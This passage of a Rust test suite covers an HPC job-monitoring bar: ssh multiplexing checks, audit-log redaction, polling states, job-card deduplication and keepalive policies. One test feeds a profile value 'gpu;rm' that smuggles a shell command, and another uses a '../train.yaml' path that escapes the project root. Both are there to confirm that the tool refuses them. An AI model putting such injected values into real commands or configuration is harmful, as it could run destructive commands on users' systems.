        // finished, and the one running job is local and observed live, so
        // the fleet is live although the cluster's session is paused.
        let automatic = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(automatic.snapshot.sessions.len(), 1);
        assert_eq!(automatic.snapshot.sessions[0].freshness, Freshness::Stale);
        let running: Vec<&JobCardSnapshot> = automatic
            .snapshot
            .jobs
            .iter()
            .filter(|job| !job.terminal)
            .collect();
        assert_eq!(running.len(), 1);
        assert_eq!(
            (running[0].job_id.as_str(), running[0].freshness),
            ("701", Freshness::Live)
        );
        assert_eq!(automatic.snapshot.fleet_freshness, Freshness::Live);
    }

    #[test]
    fn check_ssh_mux_places_fail_closed_first_splits_quoted_opts_redacts_audit_and_times_out() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let args_log = tmp.path().join("ssh.args");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(
            &fake_ssh,
            format!(
                "#!/bin/sh\nfor a in \"$@\"; do printf '%s\\n' \"$a\"; done > '{}'\nexit 0\n",
                args_log.display()
            ),
        )
        .unwrap();
        fs::set_permissions(&fake_ssh, fs::Permissions::from_mode(0o755)).unwrap();

        let opts =
            "-i \"/path with spaces/id_ed25519\" -o 'ProxyCommand=ssh -W %h:%p jump' -p 2222";
        assert!(check_ssh_mux_local(
            &fake_ssh.display().to_string(),
            "u@login.example",
            Some(opts),
            &state_dir,
        ));
        let recorded: Vec<String> = fs::read_to_string(&args_log)
            .unwrap()
            .lines()
            .map(str::to_string)
            .collect();
        // Fail-closed options come BEFORE user options; fallback ControlPath comes AFTER.
        assert_eq!(
            &recorded[..4],
            ["-o", "BatchMode=yes", "-o", "ControlMaster=no"]
        );
        assert_eq!(recorded[4], "-i");
        assert_eq!(recorded[5], "/path with spaces/id_ed25519");
        assert_eq!(recorded[6], "-o");
        assert_eq!(recorded[7], "ProxyCommand=ssh -W %h:%p jump");
        let cp_idx = recorded
            .iter()
            .position(|a| a == "ControlPath=~/.ssh/cm-%r@%h:%p")
            .unwrap();
        let port_idx = recorded.iter().position(|a| a == "2222").unwrap();
        assert!(
            cp_idx > port_idx,
            "fallback ControlPath must follow user opts: {recorded:?}"
        );

        // Audit log redacts sensitive SSH options (`-i` and `ProxyCommand`).
        let audit_raw = fs::read_to_string(state_dir.join("audit.jsonl")).unwrap();
        assert!(!audit_raw.contains("id_ed25519"), "{audit_raw}");
        assert!(!audit_raw.contains("ssh -W"), "{audit_raw}");
        assert!(audit_raw.contains("<redacted>"), "{audit_raw}");

        // Malformed quotes fail closed without spawning ssh.
        assert!(!check_ssh_mux_local(
            &fake_ssh.display().to_string(),
            "u@login.example",
            Some("-i \"unclosed"),
            &state_dir,
        ));

        // Hung ssh is killed and reaped within timeout.
        let hung_ssh = tmp.path().join("hung-ssh");
        fs::write(&hung_ssh, "#!/bin/sh\nsleep 30\n").unwrap();
        fs::set_permissions(&hung_ssh, fs::Permissions::from_mode(0o755)).unwrap();
        let t0 = Instant::now();
        assert!(!check_ssh_mux_local_with_timeout(
            &hung_ssh.display().to_string(),
            "u@login.example",
            None,
            &state_dir,
            Duration::from_millis(120),
        ));
        assert!(t0.elapsed() < Duration::from_secs(5));
    }

    #[test]
    fn poll_forwards_remote_equals_and_compose_file_isolates_errors_and_dedups_profileless_sessions()
     {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(&fake_ssh, "#!/bin/sh\nexit 0\n").unwrap();
        let args_log = tmp.path().join("compose.args");
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!(
                "#!/bin/sh\nfor a in \"$@\"; do printf '%s\\n' \"$a\"; done >> '{}'\nif [ -f fail ]; then echo 'boom\x1b[31m' >&2; exit 2; fi\ncat payload.json\n",
                args_log.display()
            ),
        )
        .unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let mk_proj = |alias: &str, fail: bool, compose_file: Option<&str>, job_id: &str| {
            let root = tmp.path().join(alias);
            fs::create_dir_all(&root).unwrap();
            if fail {
                fs::write(root.join("fail"), "1").unwrap();
            }
            let payload = serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": job_id,
                    "scheduler_state": "RUNNING",
                    "scheduler_terminal": false,
                    "attention": { "level": "ok", "headline": "ok" },
                    "freshness": { "state": "live" }
                }]
            });
            fs::write(root.join("payload.json"), payload.to_string()).unwrap();
            TrackedProject {
                alias: alias.to_string(),
                project_root: root,
                compose_file: compose_file.map(str::to_string),
                profile: None,
                remote: Some("u@shared.example".to_string()),
                notify_email_configured: false,
            }
        };
        let registry = ProjectsRegistry {
            projects: vec![
                mk_proj("broken", true, Some("broken.yaml"), "101"),
                mk_proj("alpha", false, Some("custom.yaml"), "102"),
                mk_proj("beta", false, None, "103"),
            ],
        };
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            ..BarConfig::default()
        };

        let res = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        // Error in `broken` did NOT stop `alpha` and `beta` from succeeding.
        let ids: Vec<&str> = res
            .snapshot
            .jobs
            .iter()
            .map(|j| j.job_id.as_str())
            .collect();
        assert_eq!(ids, vec!["102", "103"]);
        // All three profile-less projects share one login_host -> ONE deduplicated session row.
        assert_eq!(res.snapshot.sessions.len(), 1);
        assert_eq!(res.snapshot.sessions[0].settings_profile, None);
        assert_eq!(res.snapshot.sessions[0].login_host, "u@shared.example");
        assert_eq!(res.snapshot.sessions[0].freshness, Freshness::Offline);
        let note = res.snapshot.sessions[0].note.as_deref().unwrap();
        assert!(!note.contains('\x1b'), "error note sanitized: {note:?}");

        // `--remote=<host>` passed as ONE arg and `-f custom.yaml` forwarded.
        let argv: Vec<String> = fs::read_to_string(&args_log)
            .unwrap()
            .lines()
            .map(str::to_string)
            .collect();
        assert!(
            argv.contains(&"--remote=u@shared.example".to_string()),
            "{argv:?}"
        );
        assert!(
            !argv.contains(&"--remote".to_string()),
            "must not split --remote: {argv:?}"
        );
        assert!(
            argv.windows(2).any(|w| w == ["-f", "custom.yaml"]),
            "{argv:?}"
        );
    }

    /// One repository tracked on two clusters under the same alias: each
    /// cluster's job stays one card through failed fetches, a sign-in gap,
    /// and a keepalive pause, and a failure on one cluster is still alerted.
    #[test]
    fn same_alias_on_two_hosts_keeps_one_card_per_job_through_failed_fetches_sign_in_gaps_and_pauses()
     {
        use crate::snapshot::{MonitoringState, TransitionKind};
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let root = tmp.path().join("train");
        fs::create_dir_all(&root).unwrap();
        let signed_out_b = tmp.path().join("signed-out-b");
        let fail = tmp.path().join("fail");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(
            &fake_ssh,
            format!(
                "#!/bin/sh\nfor a in \"$@\"; do case \"$a\" in *b.example*) [ -f '{}' ] && exit 255;; esac; done\nexit 0\n",
                signed_out_b.display()
            ),
        )
        .unwrap();
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!(
                "#!/bin/sh\nfor a in \"$@\"; do case \"$a\" in --remote=*) host=\"${{a#--remote=}}\";; esac; done\nif [ -f '{}' ]; then echo 'connection reset' >&2; exit 2; fi\ncat \"payload-$host.json\"\n",
                fail.display()
            ),
        )
        .unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        // The same job ID on both clusters: two different jobs.
        let write_payload = |host: &str, state: &str, terminal: bool, level: &str| {
            let payload = serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": "501",
                    "scheduler_state": state,
                    "scheduler_terminal": terminal,
                    "attention": { "level": level, "headline": format!("trainer {level}") },
                    "freshness": { "state": "live" }
                }]
            });
            fs::write(
                root.join(format!("payload-{host}.json")),
                payload.to_string(),
            )
            .unwrap();
        };
        write_payload("u@a.example", "RUNNING", false, "running");
        write_payload("u@b.example", "RUNNING", false, "running");
        let tracked = |remote: &str| TrackedProject {
            alias: "train".to_string(),
            project_root: root.clone(),
            compose_file: None,
            profile: Some("gpu".to_string()),
            remote: Some(remote.to_string()),
            notify_email_configured: false,
        };
        let registry = ProjectsRegistry {
            projects: vec![tracked("u@a.example"), tracked("u@b.example")],
        };
        assert_eq!(
            registry.duplicate_aliases(),
            BTreeSet::from(["train".to_string()])
        );
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            ..BarConfig::default()
        };
        let paused = BarConfig {
            keepalive_policy: KeepalivePolicy::Manual,
            ..config.clone()
        };
        let cards = |snap: &BarSnapshot| -> Vec<(String, Freshness)> {
            snap.jobs
                .iter()
                .map(|j| {
                    (
                        format!("{}/{}", j.remote.as_deref().unwrap(), j.job_id),
                        j.freshness,
                    )
                })
                .collect()
        };

        let live = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(live.snapshot.jobs.len(), 2, "{:?}", cards(&live.snapshot));
        let running = |snap: &BarSnapshot| snap.jobs.iter().filter(|j| !j.terminal).count();
        assert_eq!(running(&live.snapshot), 2);
        assert!(live.snapshot.projects.iter().all(|p| p.duplicate_alias));

        // Three failed fetches in a row: both projects carry their own card.
        fs::write(&fail, "1").unwrap();
        for _ in 0..3 {
            let failed = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
            assert_eq!(
                cards(&failed.snapshot),
                [
                    ("u@a.example/501".to_string(), Freshness::Stale),
                    ("u@b.example/501".to_string(), Freshness::Stale),
                ]
            );
            assert_eq!(running(&failed.snapshot), 2);
            assert_eq!(
                failed.snapshot.monitoring_state,
                Some(MonitoringState::Unreachable)
            );
        }

        // Cluster B needs a new sign-in while A still fails.
        fs::write(&signed_out_b, "1").unwrap();
        let gap = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(
            cards(&gap.snapshot),
            [
                ("u@a.example/501".to_string(), Freshness::Stale),
                ("u@b.example/501".to_string(), Freshness::AuthRequired),
            ]
        );

        // A keepalive pause on A (B still signed out) keeps both.
        fs::remove_file(&fail).unwrap();
        let pause = poll_all_projects(&paused, &registry, &state_dir, false).unwrap();
        assert_eq!(pause.snapshot.jobs.len(), 2, "{:?}", cards(&pause.snapshot));
        let a_status = &pause.snapshot.projects[0];
        assert_eq!(a_status.state, ProjectPollState::Paused);
        assert!(!a_status.automatic_polling);
        assert_eq!(
            pause.snapshot.projects[1].state,
            ProjectPollState::AuthRequired
        );

        // A answers again: its job ran out of memory. B stays as it was.
        write_payload("u@a.example", "OUT_OF_MEMORY", true, "failed");
        let back = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(
            cards(&back.snapshot),
            [
                ("u@a.example/501".to_string(), Freshness::Live),
                ("u@b.example/501".to_string(), Freshness::AuthRequired),
            ]
        );
        assert_eq!(running(&back.snapshot), 1);
        assert_eq!(back.new_transitions.len(), 1, "{:?}", back.new_transitions);
        assert_eq!(back.new_transitions[0].kind, TransitionKind::Failed);
        assert_eq!(
            back.new_transitions[0].remote.as_deref(),
            Some("u@a.example")
        );
        assert_eq!(
            back.snapshot.monitoring_state,
            Some(MonitoringState::Partial)
        );
        assert_eq!(
            back.snapshot.projects[1].state,
            ProjectPollState::AuthRequired
        );
        assert_eq!(read_snapshot(&state_dir).unwrap(), back.snapshot);
    }

    /// Two benchmark Compose files in one repository: `jobs list` reports
    /// every job of the repository to both projects. Each job is listed once,
    /// under the project of its own Compose file; a job neither file owns is
    /// marked ambiguous and offers no job-changing action; a job submitted
    /// from outside the repository is not listed.
    #[test]
    fn two_compose_files_in_one_repository_list_each_job_once_under_its_own_project() {
        use crate::snapshot::JOB_CHANGING_ACTIONS;
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let repo = tmp.path().join("repo");
        fs::create_dir_all(repo.join("sub")).unwrap();
        let elsewhere = tmp.path().join("elsewhere");
        let entry = |id: &str, file: &Path, submit_dir: &Path| {
            serde_json::json!({
                "job_id": id,
                "scheduler_state": "RUNNING",
                "scheduler_terminal": false,
                "attention": { "level": "running", "headline": "running" },
                "freshness": { "state": "live" },
                "compose_file": file.display().to_string(),
                "submit_dir": submit_dir.display().to_string(),
            })
        };
        let payload = serde_json::json!({
            "schema_version": 1,
            "jobs": [
                entry("601", &repo.join("benchmark-a.yaml"), &repo),
                entry("602", &repo.join("benchmark-b.yaml"), &repo),
                entry("603", &repo.join("sub/other.yaml"), &repo.join("sub")),
                entry("604", &elsewhere.join("compose.yaml"), &elsewhere),
            ]
        });
        let payload_path = tmp.path().join("payload.json");
        fs::write(&payload_path, payload.to_string()).unwrap();
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!("#!/bin/sh\ncat '{}'\n", payload_path.display()),
        )
        .unwrap();
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).unwrap();
        let project = |alias: &str, file: &str| TrackedProject {
            alias: alias.to_string(),
            project_root: repo.clone(),
            compose_file: Some(file.to_string()),
            profile: None,
            remote: None,
            notify_email_configured: false,
        };
        let registry = ProjectsRegistry {
            projects: vec![
                project("bench-a", "benchmark-a.yaml"),
                project("bench-b", "benchmark-b.yaml"),
            ],
        };
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ..BarConfig::default()
        };

        for _ in 0..2 {
            let res = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
            let listed: Vec<(&str, &str, bool)> = res
                .snapshot
                .jobs
                .iter()
                .map(|j| {
                    (
                        j.job_id.as_str(),
                        j.project_alias.as_str(),
                        j.target_ambiguous,
                    )
                })
                .collect();
            assert_eq!(
                listed,
                [
                    ("601", "bench-a", false),
                    ("602", "bench-b", false),
                    ("603", "bench-a", true),
                ]
            );
            let actions = |id: &str| {
                res.snapshot
                    .jobs
                    .iter()
                    .find(|j| j.job_id == id)
                    .unwrap()
                    .actions
                    .clone()
            };
            assert!(actions("601").contains(&"restart".to_string()));
            assert!(actions("602").contains(&"cancel-graceful".to_string()));
            let ambiguous = actions("603");
            assert!(ambiguous.contains(&"watch".to_string()), "{ambiguous:?}");
            assert!(
                !ambiguous
                    .iter()
                    .any(|a| JOB_CHANGING_ACTIONS.contains(&a.as_str())),
                "{ambiguous:?}"
            );
            assert_eq!(
                res.snapshot.jobs[1].project_compose_file.as_deref(),
                Some("benchmark-b.yaml")
            );
        }
    }

    /// The bar tells apart: no project tracked, a first poll that failed,
    /// output it cannot read, a configuration it refuses, a connected fleet
    /// with nothing running, and one with a running job.
    #[test]
    fn monitoring_states_tell_no_projects_first_failure_idle_and_unreadable_apart() {
        use crate::snapshot::MonitoringState;
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let root = tmp.path().join("project");
        fs::create_dir_all(&root).unwrap();
        let mode = tmp.path().join("mode");
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!(
                "#!/bin/sh\ncase \"$(cat '{}')\" in\nfail) echo 'no such file' >&2; exit 2;;\ngarbage) echo 'not json';;\n*) cat payload.json;;\nesac\n",
                mode.display()
            ),
        )
        .unwrap();
        fs::set_permissions(&fake_bin, fs::Permissions::from_mode(0o755)).unwrap();
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ..BarConfig::default()
        };
        let write_payload = |state: &str, terminal: bool| {
            let payload = serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": "701",
                    "scheduler_state": state,
                    "scheduler_terminal": terminal,
                    "attention": { "level": "running", "headline": "job" },
                    "freshness": { "state": "live" }
                }]
            });
            fs::write(root.join("payload.json"), payload.to_string()).unwrap();
        };
        let registry = ProjectsRegistry {
            projects: vec![local_project(&root)],
        };
        let poll = |registry: &ProjectsRegistry, mode_text: &str| {
            fs::write(&mode, mode_text).unwrap();
            poll_all_projects(&config, registry, &state_dir, false)
                .unwrap()
                .snapshot
        };

        let none = poll(&ProjectsRegistry::default(), "ok");
        assert_eq!(none.monitoring_state, Some(MonitoringState::NoProjects));

        let first = poll(&registry, "fail");
        assert_eq!(first.monitoring_state, Some(MonitoringState::Unreachable));
        assert_eq!(first.fleet_freshness, Freshness::Offline);
        assert_eq!(first.last_success_unix, None);
        assert_eq!(first.projects[0].state, ProjectPollState::Unreachable);
        assert!(
            first.projects[0]
                .note
                .as_deref()
                .unwrap()
                .contains("no such file")
        );

        let unreadable = poll(&registry, "garbage");
        assert_eq!(
            unreadable.monitoring_state,
            Some(MonitoringState::Unreadable)
        );

        write_payload("COMPLETED", true);
        let idle = poll(&registry, "ok");
        assert_eq!(idle.monitoring_state, Some(MonitoringState::ConnectedIdle));
        assert_eq!(idle.fleet_freshness, Freshness::Live);
        let polled_at = idle.last_success_unix.expect("a poll succeeded");
        assert_eq!(idle.projects[0].last_success_unix, Some(polled_at));

        write_payload("RUNNING", false);
        let active = poll(&registry, "ok");
        assert_eq!(active.monitoring_state, Some(MonitoringState::Active));

        // A later failure keeps the time of the last success.
        let failed = poll(&registry, "fail");
        assert_eq!(failed.monitoring_state, Some(MonitoringState::Unreachable));
        assert_eq!(failed.fleet_freshness, Freshness::Stale);
        assert!(failed.projects[0].last_success_unix.is_some());

        let misconfigured = ProjectsRegistry {
            projects: vec![TrackedProject {
                profile: Some("gpu;rm".to_string()),
                remote: Some("u@login.example".to_string()),
                ..local_project(&root)
            }],
        };
        let refused = poll(&misconfigured, "ok");
        assert_eq!(
            refused.monitoring_state,
            Some(MonitoringState::Misconfigured)
        );
        assert!(refused.sessions.is_empty(), "nothing was contacted");
    }

    #[test]
    fn while_jobs_active_pauses_when_idle_and_cap_hours_resets_after_mux_expiry() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let ssh_exit = tmp.path().join("ssh-exit");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(
            &fake_ssh,
            format!("#!/bin/sh\nexit \"$(cat '{}')\"\n", ssh_exit.display()),
        )
        .unwrap();
        let compose_calls = tmp.path().join("compose-calls.log");
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!(
                "#!/bin/sh\necho call >> '{}'\ncat payload.json\n",
                compose_calls.display()
            ),
        )
        .unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let root = tmp.path().join("proj");
        fs::create_dir_all(&root).unwrap();
        let payload = serde_json::json!({
            "schema_version": 1,
            "jobs": [{
                "job_id": "801",
                "scheduler_state": "COMPLETED",
                "scheduler_terminal": true,
                "attention": { "level": "completed", "headline": "done" },
                "freshness": { "state": "live" }
            }]
        });
        fs::write(root.join("payload.json"), payload.to_string()).unwrap();
        let registry = ProjectsRegistry {
            projects: vec![TrackedProject {
                alias: "proj".to_string(),
                project_root: root.clone(),
                compose_file: None,
                profile: Some("haicore".to_string()),
                remote: Some("u@haicore.example".to_string()),
                notify_email_configured: false,
            }],
        };
        let config = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            keepalive_policy: KeepalivePolicy::WhileJobsActive,
            ..BarConfig::default()
        };

        // Poll 1: project not yet baselined -> runs once to establish baseline.
        // Because the job is terminal and the project is now baselined, the
        // next automatic poll will pause under WhileJobsActive.
        fs::write(&ssh_exit, "0").unwrap();
        let first = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(first.snapshot.sessions[0].freshness, Freshness::Live);
        assert!(
            !first.snapshot.projects[0].automatic_polling,
            "WhileJobsActive with only terminal jobs stops automatic polling immediately after baseline"
        );
        assert_eq!(
            fs::read_to_string(&compose_calls).unwrap().lines().count(),
            1
        );

        // Poll 2: project is now baselined with ONLY terminal jobs -> paused!
        let second = poll_all_projects(&config, &registry, &state_dir, false).unwrap();
        assert_eq!(second.snapshot.sessions[0].freshness, Freshness::Stale);
        assert!(!second.snapshot.projects[0].automatic_polling);
        assert_eq!(
            fs::read_to_string(&compose_calls).unwrap().lines().count(),
            1,
            "WhileJobsActive must not renew ControlPersist when idle"
        );

        // CapHours: seed an old session_opened_seen_unix (10h ago), expire mux,
        // and verify `!mux_live` clears it so signing back in gets a fresh cap.
        let cap_config = BarConfig {
            keepalive_policy: KeepalivePolicy::CapHours { cap_hours: 2 },
            ..config
        };
        let mut seen = load_seen_state(&state_dir);
        seen.session_opened_seen_unix.insert(
            crate::snapshot::session_key("haicore", "u@haicore.example"),
            1_000,
        );
        save_seen_state(&state_dir, &seen).unwrap();
        fs::write(&ssh_exit, "255").unwrap();
        let expired = poll_all_projects(&cap_config, &registry, &state_dir, false).unwrap();
        assert_eq!(
            expired.snapshot.sessions[0].freshness,
            Freshness::AuthRequired
        );
        assert!(
            !load_seen_state(&state_dir)
                .session_opened_seen_unix
                .contains_key(&crate::snapshot::session_key(
                    "haicore",
                    "u@haicore.example"
                )),
            "!mux_live must clear session_opened_seen_unix"
        );

        // User signs back in -> fresh CapHours window allows polling immediately!
        fs::write(&ssh_exit, "0").unwrap();
        let resigned = poll_all_projects(&cap_config, &registry, &state_dir, false).unwrap();
        assert_eq!(resigned.snapshot.sessions[0].freshness, Freshness::Live);
        assert_eq!(
            fs::read_to_string(&compose_calls).unwrap().lines().count(),
            2
        );
    }

    #[test]
    fn audit_log_rotates_above_limit_with_owner_only_permissions() {
        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        ensure_private_dir(&state_dir).unwrap();
        let path = state_dir.join("audit.jsonl");
        let mut seed = String::new();
        for i in 0..AUDIT_MAX_ENTRIES + 50 {
            let line = serde_json::to_string(&AuditLogEntry {
                ts_unix: i as u64,
                program: "ssh".to_string(),
                argv: vec!["-O".to_string(), "check".to_string()],
                exit_code: Some(0),
                duration_ms: 1,
                note: Some("mux_live".to_string()),
            })
            .unwrap();
            seed.push_str(&line);
            seed.push('\n');
        }
        fs::write(&path, seed).unwrap();

        append_audit_entry(
            &state_dir,
            &AuditLogEntry {
                ts_unix: 99_999,
                program: "ssh".to_string(),
                argv: vec!["-O".to_string(), "check".to_string()],
                exit_code: Some(0),
                duration_ms: 1,
                note: Some("newest".to_string()),
            },
        );
        let raw = fs::read_to_string(&path).unwrap();
        let lines: Vec<&str> = raw.lines().collect();
        assert_eq!(lines.len(), AUDIT_KEEP_ENTRIES);
        assert!(lines.last().unwrap().contains("99999"));
        #[cfg(unix)]
        {
            use std::os::unix::fs::PermissionsExt;
            let mode = fs::metadata(&path).unwrap().permissions().mode() & 0o777;
            assert_eq!(mode, 0o600);
        }
    }

    #[test]
    fn deduplicate_job_cards_is_order_independent_and_never_poisons_higher_rank_owner() {
        let mk_card = |root: &str,
                       compose: Option<&str>,
                       project_match: u8,
                       carried_forward: bool,
                       observed_at: u64,
                       target_ambiguous: bool| {
            JobCardSnapshot {
                job_id: "501".to_string(),
                project_alias: root.to_string(),
                project_root: format!("/work/{root}"),
                project_compose_file: compose.map(str::to_string),
                project_match,
                carried_forward,
                observed_at_unix: Some(observed_at),
                target_ambiguous,
                ..JobCardSnapshot::default()
            }
        };

        // [ROOT, ROOT, FILE] in every permutation must pick FILE with target_ambiguous == false.
        let root_a = mk_card("a", None, PROJECT_MATCH_ROOT, false, 1_000, false);
        let root_b = mk_card("b", None, PROJECT_MATCH_ROOT, false, 1_000, false);
        let file_c = mk_card("c", Some("c.yaml"), PROJECT_MATCH_FILE, false, 1_000, false);
        for order in [
            vec![root_a.clone(), root_b.clone(), file_c.clone()],
            vec![root_a.clone(), file_c.clone(), root_b.clone()],
            vec![file_c.clone(), root_a.clone(), root_b.clone()],
            vec![root_b.clone(), root_a.clone(), file_c.clone()],
        ] {
            let deduped = deduplicate_job_cards(order);
            assert_eq!(deduped.len(), 1);
            assert_eq!(deduped[0].project_alias, "c");
            assert!(
                !deduped[0].target_ambiguous,
                "lower-ranked tie must not poison exact file owner"
            );
        }

        // Equal-rank distinct projects mark the job ambiguous.
        let tied = deduplicate_job_cards(vec![root_a.clone(), root_b.clone()]);
        assert_eq!(tied.len(), 1);
        assert!(tied[0].target_ambiguous);

        // Carried-forward ambiguous + fresh exact owner in both orders: fresh wins cleanly.
        let carried_ambig = mk_card("old", None, 0, true, 900, true);
        for order in [
            vec![carried_ambig.clone(), file_c.clone()],
            vec![file_c.clone(), carried_ambig.clone()],
        ] {
            let deduped = deduplicate_job_cards(order);
            assert_eq!(deduped.len(), 1);
            assert_eq!(deduped[0].project_alias, "c");
            assert!(
                !deduped[0].target_ambiguous,
                "carried-forward ambiguity must not poison fresh exact owner"
            );
        }

        // Among carried-forward cards, strictly newer observation beats older ambiguous one.
        let carried_newer = mk_card("new", None, 0, true, 950, false);
        for order in [
            vec![carried_ambig.clone(), carried_newer.clone()],
            vec![carried_newer.clone(), carried_ambig.clone()],
        ] {
            let deduped = deduplicate_job_cards(order);
            assert_eq!(deduped.len(), 1);
            assert_eq!(deduped[0].project_alias, "new");
            assert!(!deduped[0].target_ambiguous);
        }
    }

    #[test]
    fn lexically_normal_preserves_leading_parent_traversal_and_rejects_escaping_compose_file() {
        assert_eq!(
            lexically_normal(Path::new("../train.yaml")),
            PathBuf::from("../train.yaml")
        );
        assert_ne!(
            lexically_normal(Path::new("../train.yaml")),
            lexically_normal(Path::new("train.yaml"))
        );
        assert_eq!(
            lexically_normal(Path::new("../../train.yaml")),
            PathBuf::from("../../train.yaml")
        );
        assert_eq!(
            lexically_normal(Path::new("sub/../../train.yaml")),
            PathBuf::from("../train.yaml")
        );
        assert_eq!(
            lexically_normal(Path::new("sub/../train.yaml")),
            PathBuf::from("train.yaml")
        );
        assert_eq!(
            lexically_normal(Path::new("/../train.yaml")),
            PathBuf::from("/train.yaml")
        );
        assert_eq!(
            lexically_normal(Path::new("/a/../../train.yaml")),
            PathBuf::from("/train.yaml")
        );

        let project = TrackedProject {
            alias: "escape".to_string(),
            project_root: PathBuf::from("/work/repo"),
            compose_file: Some("../train.yaml".to_string()),
            profile: Some("gpu".to_string()),
            remote: Some("u@login.example".to_string()),
            notify_email_configured: false,
        };
        let item = serde_json::json!({
            "compose_file": "/staged/repo/train.yaml",
            "submit_dir": "/staged/repo",
        });
        assert_eq!(
            project_match(&item, &project),
            None,
            "../train.yaml must never normalize to train.yaml"
        );
    }

    #[test]
    fn automatic_polling_reflects_keepalive_policy_after_polling_and_on_failures() {
        use std::os::unix::fs::PermissionsExt;

        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
        let fake_ssh = tmp.path().join("ssh");
        fs::write(&fake_ssh, "#!/bin/sh\nexit 0\n").unwrap();
        let fail_flag = tmp.path().join("fail");
        let fake_bin = tmp.path().join("hpc-compose");
        fs::write(
            &fake_bin,
            format!(
                "#!/bin/sh\nif [ -f '{}' ]; then echo 'err' >&2; exit 2; fi\ncat payload.json\n",
                fail_flag.display()
            ),
        )
        .unwrap();
        for script in [&fake_ssh, &fake_bin] {
            fs::set_permissions(script, fs::Permissions::from_mode(0o755)).unwrap();
        }
        let root = tmp.path().join("proj");
        fs::create_dir_all(&root).unwrap();
        let write_job = |terminal: bool| {
            let payload = serde_json::json!({
                "schema_version": 1,
                "jobs": [{
                    "job_id": "901",
                    "scheduler_state": if terminal { "COMPLETED" } else { "RUNNING" },
                    "scheduler_terminal": terminal,
                    "attention": { "level": if terminal { "completed" } else { "running" }, "headline": "job" },
                    "freshness": { "state": "live" }
                }]
            });
            fs::write(root.join("payload.json"), payload.to_string()).unwrap();
        };
        let registry = ProjectsRegistry {
            projects: vec![TrackedProject {
                alias: "proj".to_string(),
                project_root: root.clone(),
                compose_file: None,
                profile: Some("haicore".to_string()),
                remote: Some("u@haicore.example".to_string()),
                notify_email_configured: false,
            }],
        };

        // Under Manual policy, even a manual poll (state == Live) or a failure
        // must report automatic_polling == false.
        write_job(false);
        let manual_cfg = BarConfig {
            hpc_compose_bin: fake_bin.display().to_string(),
            ssh_bin: fake_ssh.display().to_string(),
            keepalive_policy: KeepalivePolicy::Manual,
            ..BarConfig::default()
        };
        let manual_live = poll_all_projects(&manual_cfg, &registry, &state_dir, true).unwrap();
        assert_eq!(
            manual_live.snapshot.projects[0].state,
            ProjectPollState::Live
        );
        assert!(!manual_live.snapshot.projects[0].automatic_polling);

        fs::write(&fail_flag, "1").unwrap();
        let manual_fail = poll_all_projects(&manual_cfg, &registry, &state_dir, true).unwrap();
        assert_eq!(
            manual_fail.snapshot.projects[0].state,
            ProjectPollState::Unreachable
        );
        assert!(!manual_fail.snapshot.projects[0].automatic_polling);
        fs::remove_file(&fail_flag).unwrap();

        // Under WhileJobsActive: active job -> automatic_polling == true; once
        // the job turns terminal, automatic_polling immediately flips to false.
        let active_cfg = BarConfig {
            keepalive_policy: KeepalivePolicy::WhileJobsActive,
            ..manual_cfg
        };
        write_job(false);
        let running = poll_all_projects(&active_cfg, &registry, &state_dir, false).unwrap();
        assert!(running.snapshot.projects[0].automatic_polling);

        write_job(true);
        let ended = poll_all_projects(&active_cfg, &registry, &state_dir, false).unwrap();
        assert_eq!(ended.snapshot.projects[0].state, ProjectPollState::Live);
        assert!(!ended.snapshot.projects[0].automatic_polling);
    }

    #[test]
    fn missing_project_root_is_misconfigured_and_missing_binary_reports_path_and_config_hint() {
        let tmp = tempfile::tempdir().unwrap();
        let state_dir = tmp.path().join("state");
